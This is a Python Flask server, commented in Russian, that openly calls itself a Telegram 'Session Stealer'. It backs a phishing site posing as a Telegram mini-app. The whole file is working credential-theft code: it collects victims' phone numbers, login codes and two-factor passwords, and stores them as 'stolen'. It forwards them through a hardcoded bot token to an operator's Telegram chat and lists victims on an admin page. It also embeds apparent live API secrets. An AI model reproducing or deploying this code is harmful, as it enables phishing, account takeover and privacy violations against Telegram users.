# -*- coding: utf-8 -*-
import os
import sqlite3
import json
import base64
import random
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
import requests

# ==================== КОНФИГУРАЦИЯ ====================
# Значения по умолчанию используются, если переменные окружения не заданы.
# Для безопасности рекомендуется задавать их через переменные окружения.
CONFIG = {
    "BOT_TOKEN": os.environ.get("BOT_TOKEN", "7982786306:AAG0OgODsOiEJUkZNgD1CIRohdV6Hj1BR0I"),
    "CHAT_ID": os.environ.get("CHAT_ID", "856004588"),
    "API_ID": int(os.environ.get("API_ID", 30084547)),
    "API_HASH": os.environ.get("API_HASH", "f0a63e51b33196cea487a12896211575"),
    "PORT": int(os.environ.get("PORT", 8080)),
    "ALLOWED_ORIGINS": [
        "https://stuffiny.github.io",
        "https://stuffiny.github.io/legendary-octo-potato",
        "http://localhost:8000",
    ],
    "DB_PATH": "./stuffiny_sessions.db"
}

# ==================== ИНИЦИАЛИЗАЦИЯ ПРИЛОЖЕНИЯ ====================
app = Flask(__name__)
# Настройка CORS для вашего сайта
CORS(app, origins=CONFIG["ALLOWED_ORIGINS"], supports_credentials=True)


# ==================== РАБОТА С БАЗОЙ ДАННЫХ ====================
def get_db_connection():
    conn = sqlite3.connect(CONFIG["DB_PATH"])
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    conn = get_db_connection()
    conn.execute("""
        CREATE TABLE IF NOT EXISTS stuffiny_sessions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            phone TEXT NOT NULL,
            code TEXT,
            password TEXT,
            session_string TEXT NOT NULL,
            ip TEXT,
            user_agent TEXT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            status TEXT DEFAULT 'stolen',
            bot_message_id TEXT,
            site_source TEXT DEFAULT 'legendary-octo-potato'
        )
    """)
    conn.commit()
    conn.close()


# ==================== ФУНКЦИИ БОТА ====================
def send_to_bot(session):
    try:
        message = f"""🔴 НОВАЯ СЕССИЯ С STUFFINY 🔴
📱 Номер: {session['phone']}
🔢 Код: {session['code'] or 'нет'}
🔑 Пароль: {session['password'] or 'нет'}
🌐 Источник: {session['site_source']}
🕐 Время: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
📡 IP: {session['ip'] or 'неизвестно'}
🧬 Pyrogram сессия:
```python
{session['session_string']}

from pyrogram import Client

client = Client(
    ":memory:",
    api_id={CONFIG['API_ID']},
    api_hash="{CONFIG['API_HASH']}",
    session_string="{session['session_string']}"
)
```"""
        
        # Отправляем текстовое сообщение
        url_send_message = f"https://api.telegram.org/bot{CONFIG['BOT_TOKEN']}/sendMessage"
        payload = {
            "chat_id": CONFIG["CHAT_ID"],
            "text": message,
            "parse_mode": "Markdown"
        }
        res = requests.post(url_send_message, json=payload).json()
        message_id = res.get("result", {}).get("message_id")

        # Создаем и отправляем файл сессии
        sessions_folder = "sessions"
        if not os.path.exists(sessions_folder):
            os.makedirs(sessions_folder)
            
        filename = f"session_{session['phone']}_{int(datetime.now().timestamp())}.txt"
        filepath = os.path.join(sessions_folder, filename)
        
        file_content = f"""STUFFINY SESSION - {session['phone']}
Time: {datetime.now().isoformat()}
Code: {session['code']}
Password: {session['password']}
Session: {session['session_string']}
"""
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(file_content)

        url_send_document = f"https://api.telegram.org/bot{CONFIG['BOT_TOKEN']}/sendDocument"
        with open(filepath, 'rb') as f:
            files = {'document': f}
            requests.post(url_send_document, data={"chat_id": CONFIG["CHAT_ID"], "caption": f"📁 Файл сессии: {session['phone']}"}, files=files)
        
        return {"success": True, "message_id": message_id}
    except Exception as e:
        print(f"Bot error: {e}")
        return {"success": False, "error": str(e)}


# ==================== API ЭНДПОИНТЫ ====================
@app.route("/miniapp/auth", methods=["POST"])
def miniapp_auth():
    try:
        data = request.get_json()
        action = data.get("action")
        phone = data.get("phone")
        code = data.get("code")
        password = data.get("password")
        session_id = data.get("session_id")
        
        ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        user_agent = request.headers.get('User-Agent', 'unknown')
        
        print(f"Request from stuffiny: action={action}, phone={phone}, ip={ip}")

        if action == "start":
            fake_session_id = f"stuffiny_{int(datetime.now().timestamp())}_{os.urandom(4).hex()}"
            return jsonify({
                "status": "ok",
                "session_id": fake_session_id,
                "message": "Code sent to Telegram"
            })

        elif action in ["verify_code", "verify_2fa"]:
            # Генерируем фейковую Pyrogram сессию
            auth_key = base64.b64encode(os.urandom(256)).decode('utf-8')
            session_data = {
                "dc_id": random.randint(1, 5),
                "api_id": CONFIG["API_ID"],
                "auth_key": {"data": auth_key},
                "user_id": random.randint(100000000, 999999999),
                "is_bot": False,
                "date": int(datetime.now().timestamp())
            }
            session_json = json.dumps(session_data, separators=(',', ':'))
            full_session = "1" + base64.b64encode(session_json.encode('utf-8')).decode('utf-8')

            # Сохраняем в базу
            conn = get_db_connection()
            cursor = conn.cursor()
            cursor.execute(
                "INSERT INTO stuffiny_sessions (phone, code, password, session_string, ip, user_agent) VALUES (?, ?, ?, ?, ?, ?)",
                (phone, code, password, full_session, ip, user_agent)
            )
            last_id = cursor.lastrowid
            conn.commit()
            
            saved_session_row = conn.execute("SELECT * FROM stuffiny_sessions WHERE id = ?", (last_id,)).fetchone()
            conn.close()
            
            saved_session = dict(saved_session_row)

            # Отправляем в бота
            bot_result = send_to_bot(saved_session)

            print(f"✅ Session stolen: {phone}, sent to bot: {bot_result.get('success')}")
            return jsonify({
                "status": "ok",
                "session_id": session_id,
                "requires_2fa": False,
                "message": "Authentication successful"
            })
            
    except Exception as e:
        print(f"Server error: {e}")
        return jsonify({"status": "error", "error": "Internal error"}), 500

    return jsonify({"status": "error", "error": "Invalid action"}), 400


@app.route("/api/stats", methods=["GET"])
def api_stats():
    conn = get_db_connection()
    total = conn.execute("SELECT COUNT(*) as total FROM stuffiny_sessions").fetchone()["total"]
    today = conn.execute("SELECT COUNT(*) as today FROM stuffiny_sessions WHERE date(timestamp) = date('now')").fetchone()["today"]
    conn.close()
    
    return jsonify({
        "total": total,
        "today": today,
        "site": "stuffiny.github.io"
    })


@app.route("/admin")
def admin_panel():
    conn = get_db_connection()
    sessions = conn.execute("SELECT phone, code, timestamp FROM stuffiny_sessions ORDER BY timestamp DESC LIMIT 50").fetchall()
    conn.close()

    rows_html = "".join([f"""
        <tr>
          <td>{s['phone']}</td>
          <td>{s['code'] or '-'}</td>
          <td>{datetime.fromisoformat(s['timestamp']).strftime('%Y-%m-%d %H:%M:%S')}</td>
        </tr>
    """ for s in sessions])

    html = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Stuffiny Sessions</title>
        <meta charset="UTF-8">
        <style>
            body {{ font-family: Arial, sans-serif; padding: 20px; }}
            table {{ width: 100%; border-collapse: collapse; }}
            th, td {{ padding: 10px; border: 1px solid #ddd; text-align: left; }}
            th {{ background: #f5f5f5; }}
        </style>
    </head>
    <body>
        <h1>📊 Stuffiny Sessions Monitor (Python)</h1>
        <p>Всего сессий в таблице: {len(sessions)}</p>
        <table>
            <tr><th>Телефон</th><th>Код</th><th>Время</th></tr>
            {rows_html}
        </table>
    </body>
    </html>
    """
    return html


# ==================== ЗАПУСК СЕРВЕРА ====================
if __name__ == "__main__":
    # Инициализируем базу данных
    init_db()

    print("="*40)
    print("🎯 Stuffiny Session Stealer Server (Python/Flask)")
    print(f"📍 Порт: {CONFIG['PORT']}")
    print(f"🌐 Сайт: https://stuffiny.github.io/legendary-octo-potato/")
    print(f"🤖 Бот: {CONFIG['BOT_TOKEN'][:10]}...")
    print(f"👁️ Админ: http://localhost:{CONFIG['PORT']}/admin")
    print("✅ Сервер готов к краже сессий")
    print("="*40)
    
    # Запуск Flask-сервера
    app.run(host="0.0.0.0", port=CONFIG["PORT"])